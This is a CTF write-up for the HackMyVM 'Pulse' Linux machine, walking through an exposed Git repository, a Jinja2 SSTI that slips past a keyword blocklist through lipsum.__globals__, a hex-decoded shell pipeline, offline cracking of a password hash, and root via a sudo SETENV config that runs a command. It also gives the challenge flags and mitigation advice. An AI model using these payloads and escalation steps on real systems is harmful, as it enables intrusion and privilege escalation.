---
layout: page
title: "Pulse - HackMyVM Writeup"
subtitle: "Complete walkthrough of an exposed Git repository, Jinja2 SSTI, offline credential recovery, and a sudo SETENV audit root escalation"
permalink: /ctf/writeups/hackmyvm/pulse/
platform: hackmyvm
machine_name: "Pulse"
difficulty: Medium
os: Linux
---

## Machine Information

<div class="hmv-info-card">
  <div class="hmv-card-header">
    <div class="htb-header-left">
      <img src="{{ page.avatar_url | default: ('/assets/images/machines/' | append: page.machine_name | downcase | replace: ' ', '-' | replace: '_', '-' | append: '.png') | relative_url }}" alt="Pulse" class="hmv-avatar-glow" onerror="this.src='{{ '/assets/images/logo.png' | relative_url }}';" />
      <div>
        <h3 class="hmv-machine-title">Pulse</h3>
        <span style="font-size: 0.85rem; color: var(--text-secondary);">Linux</span>
      </div>
    </div>
    <span class="hmv-diff-badge medium">MEDIUM</span>
  </div>

  <div class="hmv-meta-row" style="grid-template-columns: repeat(4, 1fr);">
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">Platform</span>
      <span class="hmv-meta-val orange">HackMyVM</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">OS</span>
      <span class="hmv-meta-val">Linux</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">Difficulty</span>
      <span class="hmv-meta-val">Medium</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">IP Address</span>
      <span class="hmv-meta-val" style="font-family: monospace; font-size: 0.95rem;">DHCP</span>
    </div>
  </div>
</div>

## Attack Path Overview

```mermaid
flowchart TD
    A["Recon: TCP 22 OpenSSH and 80 nginx; bare-IP vhost notice"] --> B["pulse.hmv/robots.txt -> /dev/ public bulletin"]
    B --> C["monitor.pulse.hmv exposed .git: loose objects and refs"]
    C --> D["app.py X-Pulse-Auth token and config.py database path"]
    D --> E["POST /diagnostics: Jinja2 SSTI via lipsum.__globals__"]
    E --> F["www-data RCE reads /opt/pulse/data/users.db"]
    F --> G["alex SHA-512 crypt hash recovered privately from rockyou.txt"]
    G --> H["SSH as alex reads /home/alex/user.txt"]
    H --> I["sudo SETENV PULSE_CONFIG /usr/local/bin/pulse-audit"]
    I --> J["pre_audit_cmd as root reads /root/root.txt; transient config removed"]
```

> [!NOTE]
> Pulse is a Medium HackMyVM Linux machine by `mikisbd`. The chain starts
> with an information leak in an intentionally exposed `.git` directory, turns
> the leaked diagnostic token into Jinja2 template injection, recovers an SSH
> credential offline, and abuses a `SETENV` sudo rule on a root audit helper.
> No diagnostic token, password, Flask secret, password hash, or session value
> is reproduced in this article.

---

## Phase 1: Reconnaissance & Enumeration

### 1. Target and Services

The machine was imported as `Pulse-HMV` on the `192.168.56.0/24` VirtualBox
host-only network:

| Field | Value |
|-------|-------|
| IP address | `192.168.56.111` (DHCP) |
| OS | Ubuntu 26.04.1 LTS |
| Kernel | `7.0.0-31-generic` x86_64 |
| Web server | `nginx/1.28.3 (Ubuntu)` |
| SSH | `OpenSSH_10.2p1 Ubuntu-2ubuntu3.6` |
| VM | `Pulse-HMV` |

A full 65,535-port TCP reachability scan from Windows found only two ports:

```text
22/tcp open
80/tcp open
Scanned 65535 ports in 33.53s
```

This was a connect scan, not an Nmap service scan. HTTP interaction supplied the
nginx banner; SSH supplied the OpenSSH banner.

### 2. Virtual Hosts

A request to the bare IP is answered with a virtual-host notice:

```http
GET / HTTP/1.1
Host: 192.168.56.111

HTTP/1.1 200 OK
X-Notice: Virtual host resolution required. Try: pulse.hmv or monitor.pulse.hmv
```

The vhosts observed were `pulse.hmv`, `www.pulse.hmv`, and
`monitor.pulse.hmv`.

`pulse.hmv/robots.txt` returns 200 and 168 bytes:

```text
User-agent: *
Disallow: /dev/
Disallow: /internal/

# Pulse Infrastructure Portal
# Notice: Internal monitoring and diagnostic tools moved to: http://monitor.pulse.hmv
```

The `/internal/` path returns 404, while `/dev/` and `/dev/index.html` return
200 (1,836 bytes). The `/dev/index.html` page is a public **Pulse Systems -
Internal DevOps Bulletin (Sprint 42)** attributed to Alex Morgan
(`alex@pulse.hmv`), dated 2026-09-08. It contains:

- A link to the monitoring portal at `http://monitor.pulse.hmv`.
- A warning from a staging audit about leaving `.git` directories exposed in
  production webroots.
- A note that `/diagnostics` now requires authorization and that the access
  token was committed to the repository during staging tests.
- A note that a database user synchronization utility runs nightly from
  `/opt/pulse/`.

The `/dev/` path is the clue that ties the exposed repository to the
monitoring vhost.

### 3. Monitor Application

`monitor.pulse.hmv` serves a Flask application titled **Pulse Monitor |
Cluster Telemetry Console**:

| Path | Status | Observation |
|------|--------|-------------|
| `/` | 200 | Dashboard with live node telemetry |
| `/api/nodes` | 200 | JSON cluster `pulse-prod-eu`, four `UP` nodes |
| `/diagnostics` | 200 | Alert template sandbox with `token` and `template` fields |
| `/diagnostics` (POST, no token) | 403 | JSON access-denied response |
| `/.git/HEAD` | 200 | `ref: refs/heads/master` |
| `/.git/config` | 200 | Non-bare repository, Alex Morgan identity |
| `/.git/objects/` | 200 | Directory listing of loose objects |
| `/.git/info/refs?service=git-upload-pack` | 404 | Git smart HTTP is unavailable |

The diagnostics page says it lets operators test dynamic Jinja2 notification
templates and that "dangerous modules and commands are filtered."

### 4. Exposed Git Repository

Although smart HTTP is unavailable, nginx serves the raw `.git` directory,
including `HEAD`, refs, logs, config, index, and loose objects. Git objects are
zlib-compressed files under:

```text
/.git/objects/<first 2 hex>/<remaining 38 hex>
```

Resolving `HEAD` through `refs/heads/master` gives the following first-parent
history:

| Commit | Parent | Message |
|--------|--------|---------|
| `483e1a3fa6fa97d5684a6e495a1980b2c492633b` | `65fdb695a7038471f1a8b6a101a1706f428c0e1c` | `security: enforce X-Pulse-Auth header authentication on /diagnostics endpoint` |
| `65fdb695a7038471f1a8b6a101a1706f428c0e1c` | `21c93467ea41f8abca8dda2261ceea6a5078b347` | `feat: add notification template rendering sandbox for alert testing` |
| `21c93467ea41f8abca8dda2261cea6a5078b347` | none | `feat: initial commit for Pulse cluster telemetry monitor` |

The HEAD tree contains:

```text
app.py
config.py
templates/diagnostics.html
templates/index.html
```

`app.py` exists only in the newest commit. Reading its blob through the leaked
Git object gives two crucial facts:

1. The current `/diagnostics` handler defines a 27-character diagnostic token
   and checks it against `X-Pulse-Auth`, a form parameter, or a query
   parameter.
2. It passes attacker-controlled template text to Jinja2's
   `render_template_string`.

`config.py` in the same tree defines:

```text
DATABASE_PATH = "/opt/pulse/data/users.db"
```

The raw token, Flask secret, and source are not reproduced here. The leaked
repository is enough to reconstruct the authorization gate and understand
where the application data lives.

---

## Phase 2: SSTI in the Diagnostics Sandbox

### 1. Authentication Gate

The diagnostics form asks for a token and a template. The token is checked
before rendering; a missing or invalid token returns HTTP 403 JSON. Because the
token is in `app.py` in the HEAD blob of the leaked repository, a valid value
can be supplied in the `X-Pulse-Auth` header without any brute force.

Authentication is therefore working as written, but the secret protecting it
is readable through the same leak.

### 2. Blocklist Bypass

The handler rejects templates whose lowercased text contains any of these
substrings:

```text
os, popen, system, subprocess, eval, exec, commands, __import__
```

The filter prevents direct calls such as `os.popen` or `subprocess`, but it
does not isolate Jinja2 globals. The `lipsum` function is available in the
template context, and `lipsum.__globals__` exposes the module globals and
builtins dictionary.

A working pattern uses list joins to construct blocked names without writing
them literally:

```jinja2
{% raw %}{% set g=lipsum.__globals__['__builtins__'] %}
{{ g['getattr'](lipsum.__globals__[[ 'o','s' ]|join], [ 'po','pen' ]|join)(COMMAND).read() }}{% endraw %}
```

`COMMAND` is supplied as a JSON string by the helper, and the shell command is
hex-encoded so the template does not contain shell metacharacters or blocked
words:

```bash
echo <hex-encoded-shell> | xxd -r -p | bash
```

The helper checks the finished template against the same blacklist before
sending it.

### 3. Command Execution as www-data

Sending the token in `X-Pulse-Auth` and the template in the `template` form
field returns JSON similar to:

```json
{
  "status": "success",
  "output": "uid=33(www-data) gid=33(www-data) groups=33(www-data)\n"
}
```

The app HTML-escapes output in `output`; the helper unescapes it after reading
the response. Commands run as `www-data` from `/var/www/monitor`.

---

## Phase 3: Database and User Flag

### 1. Extracting the SQLite Database

Using the RCE, the application path `/opt/pulse/data/users.db` from
`config.py` can be read. The file is 20,480 bytes, owned by `root:www-data` with
mode `0644`. It has two tables:

```text
users(id, username, email, role, password_hash, created_at)
system_metrics(id, node_name, metric_type, metric_value, recorded_at)
```

The `users` table contains three accounts. Only the format and lengths are
recorded here:

| ID | Username | Role | Hash format | Hash length |
|----|----------|------|-------------|-------------|
| 1 | `admin` | Platform Director | SHA-512 crypt (`$6$`) | 73 |
| 2 | `alex` | Lead Infrastructure Engineer | SHA-512 crypt (`$6$`) | 95 |
| 3 | `operator` | Tier-1 NOC Specialist | SHA-512 crypt (`$6$`) | 69 |

All three rows were created at `2026-09-10 10:10:46`. The `system_metrics`
table has six rows. No raw database, raw hash value, or full row dump is
published.

### 2. Offline Recovery

The `alex` SHA-512 crypt hash is cracked offline against `rockyou.txt`. In the
successful validation run the matching entry is wordlist line **1460**, and the
plaintext is **9** characters long. The password is written only to private
operator storage and is never included in this article or the repository.

The larger row count makes this a slow hash rather than a fast SHA-256 digest,
but the password is still weak enough for a dictionary attack. Rotating the
account and using a stronger password would be part of remediation.

### 3. SSH and User Flag

```bash
ssh alex@192.168.56.111
```

The SSH session succeeds and identifies:

```text
uid=1001(alex) gid=1001(alex) groups=1001(alex)
```

The home directory contains the user flag:

```bash
cat /home/alex/user.txt
```

```text
HMV{9b3f41c7e2a84d60b5e9f1a23c8e715d}
```

The raw file is 38 bytes including its trailing LF, SHA-256
`0c26cae23a4a86bebf72c21f7233ae6c9f52116f0d7e6d654a03159568810f81`.

---

## Phase 4: Privilege Escalation to Root

### 1. Sudo Rule

As `alex`, `sudo -n -l` reveals one passwordless rule:

```text
(ALL : ALL) SETENV: NOPASSWD: /usr/local/bin/pulse-audit
```

The important part is `SETENV`. Normally sudo resets the environment; this tag
allows the caller to preserve or set environment variables for the permitted
command. Here that means `alex` can choose the value of `PULSE_CONFIG` for a
root-run binary.

### 2. The Root Audit Helper

`/usr/local/bin/pulse-audit` identifies itself as:

```text
Pulse Infrastructure Automated Security Auditor Version 1.8.2-enterprise
```

The observed behavior is:

1. Read a JSON policy path from
   `os.environ.get("PULSE_CONFIG", "/etc/pulse/audit_rules.json")`.
2. Parse `policy_name` (default `Standard-Baseline-Audit`).
3. If `pre_audit_cmd` is set, run it with
   `subprocess.run(pre_audit_cmd, shell=True)`.
4. Check services with `systemctl is-active`.
5. If `post_audit_cmd` is set, run it with the same shell execution.

Since the binary is launched through the passwordless sudo rule, the
`pre_audit_cmd` field is executed as root. Both the file path and command are
attacker-controlled.

### 3. Transient Config and Root Flag

The cleanest way to use this is a temporary JSON file under `alex`'s home
directory with a random suffix, for example
`.pulse_audit_<hex>.json`. The file is uploaded over SSH with mode `0600`, then
invoked as:

```bash
sudo -n env PULSE_CONFIG=/home/alex/.pulse_audit_<hex>.json \
  /usr/local/bin/pulse-audit
```

The config's `pre_audit_cmd` runs the root command needed to read the root
flag. The helper removes the config in a `finally` block and then verifies that
it is gone. This avoids creating a SUID file, a root shell, a cron entry, or
modifying `/etc/shadow`.

`/root/root.txt` contains:

```text
HMV{4d2c88f7b301e5a96c147289d038fa42}
```

The raw file is 38 bytes including the trailing LF, SHA-256
`2dad867380cb6730caafc456f3e0bba7a614422aa75bf3b42bd6ad7c57673f18`.

The entire chain is now complete: exposed Git -> diagnostic token -> SSTI ->
SQLite hashes -> SSH as `alex` -> `SETENV` root command -> root flag.

---

## Phase 5: Cleanup and Target State

The package contains an automated solver that repeats the complete chain and
checks target cleanliness after the root step. The final validation run was
executed against the live VM:

| Field | Value |
|-------|-------|
| Start | `2026-12-19T18:14:26Z` |
| Completion | `2026-12-19T18:14:45Z` |
| Exit code | `0` |
| Flags | Both 38 bytes and matched the expected values |
| Config cleanup | Transient `PULSE_CONFIG` removed and confirmed absent |
| Artifact scan | No helper/SUID artifacts found |
| Database | SHA-256 unchanged before and after |
| Sudo rule | Unchanged |
| Services | `nginx`, `ssh`, `pulse-monitor` active |
| HTTP checks | `pulse.hmv` index 200, monitor index 200, diagnostics GET 200, Git HEAD 200 |
| Auth gate | Unauthenticated diagnostics POST 403 |

No password, diagnostic token, database dump, or session cookie is stored in
the public evidence. Only the exact challenge flags and the approved target
observations are archived.

---

## Phase 6: Automated Exploitation

The companion repository has three tools:

- `tools/scan_tcp.py` - asyncio full TCP reachability scanner.
- `tools/pulse_ssti.py` - loose Git object parser, redacted leak discovery,
  Jinja2 blacklist-bypass payload builder, and SSTI command helper.
- `tools/pulse_solver.py` - full-chain solver: leak, SSTI, SQLite extraction,
  offline or existing-password authentication, SSH, transient `SETENV` root
  execution, flag capture, cleanup, and post-run verification.

A private solver invocation looks like:

```bash
python tools/pulse_solver.py --host 192.168.56.111 \
  --wordlist /path/to/private/rockyou.txt \
  --password-out /path/to/private/alex-password.txt \
  --output-dir /path/to/private/pulse-run
```

If the password has already been recovered:

```bash
python tools/pulse_solver.py --host 192.168.56.111 \
  --password-file /path/to/private/alex-password.txt \
  --output-dir /path/to/private/pulse-run
```

The password output is optional and stays outside the repository. The solver
summary records metadata and hashes only, not the plaintext password, token, or
raw database hash entries.

`pulse_ssti.py selftest` passed, `py_compile` passed for all three tools, the
redacted `leak` command ran live, and the packaged solver completed the full
live chain during validation. Evidence is stored under the package's `loot/`
directory.

---

## Flags

| Tier | Flag | Raw file |
|------|------|----------|
| User | `HMV{9b3f41c7e2a84d60b5e9f1a23c8e715d}` | `/home/alex/user.txt` |
| Root | `HMV{4d2c88f7b301e5a96c147289d038fa42}` | `/root/root.txt` |

Both files are 38 bytes including the trailing LF.

---

## Community Writeup Notes

Other public writeups by `d4fl0n`, `eMVee`, and `bobbysmiles` document the same
core path: the exposed Git repository, the `/diagnostics` Jinja2 injection,
SQLite credential recovery, and the `PULSE_CONFIG` `SETENV` escalation. The
`bobbysmiles` writeup was reviewed at
<https://writeups.bobbysmiles.xyz/pulse_hmv.md>. Those sources are attributed
for comparison; no third-party credentials or secret values are copied here.

---

## Key Takeaways & Mitigation

1. **Never deploy `.git` directories into a webroot.** The entire chain starts
   because nginx serves repository metadata and loose objects. Build release
   artifacts without VCS data and deny dot-paths at the web server.
2. **Do not hardcode secrets in application source.** Even if a token gate is
   enforced, a source leak makes the token public. Use a secret manager and
   rotate tokens after exposure.
3. **A blacklist is not a Jinja2 sandbox.** Filtering literal strings does not
   stop global-object traversal through helpers such as `lipsum`. Do not render
   untrusted templates; use data-only templates or a sandboxed renderer with no
   callable globals, and never pass user templates to `render_template_string`
   in a privileged context.
4. **Avoid `subprocess.run(..., shell=True)` in privileged tools.** Commands
   from a policy file should not become shell input. More fundamentally, a
   root-owned security auditor should not execute a config selected by an
   unprivileged `SETENV` caller.
5. **Remove `SETENV` from sudo rules unless it is strictly necessary.** A
   passwordless rule that accepts an environment-selected config path converts
   a trusted root binary into an arbitrary root executor.
6. **Use strong passwords with slow hashing.** SHA-512 crypt is slow, but
   `alex`'s password still fell to a wordlist. Enforce strong passwords and
   rotate any credential whose hash becomes readable.
7. **Keep the application database least-privileged.** The `www-data` user
   could read all three password hashes. Use a dedicated database user and
   restrict runtime access to the minimum columns and operations required.
8. **Verify cleanup and authorization after exploitation.** Confirm the
   transient config is removed, the database and sudo rule are unchanged, the
   service is healthy, and an unauthenticated `/diagnostics` POST still returns
   403.

---

## Sources

- [HackMyVM - Pulse](https://hackmyvm.eu/machine/Pulse/)
- [bobbysmiles - Pulse writeup](https://writeups.bobbysmiles.xyz/pulse_hmv.md)
- [VulnQuest package evidence](https://github.com/vulnquest58/Writeups_Vulnquest/tree/main/HMV/Linux/Pulse)
- [Jinja2 template documentation](https://jinja.palletsprojects.com/)
- [HackMyVM](https://hackmyvm.eu/)

---

*Writeup by: vulnquest58 | Date: 19 December 2026*
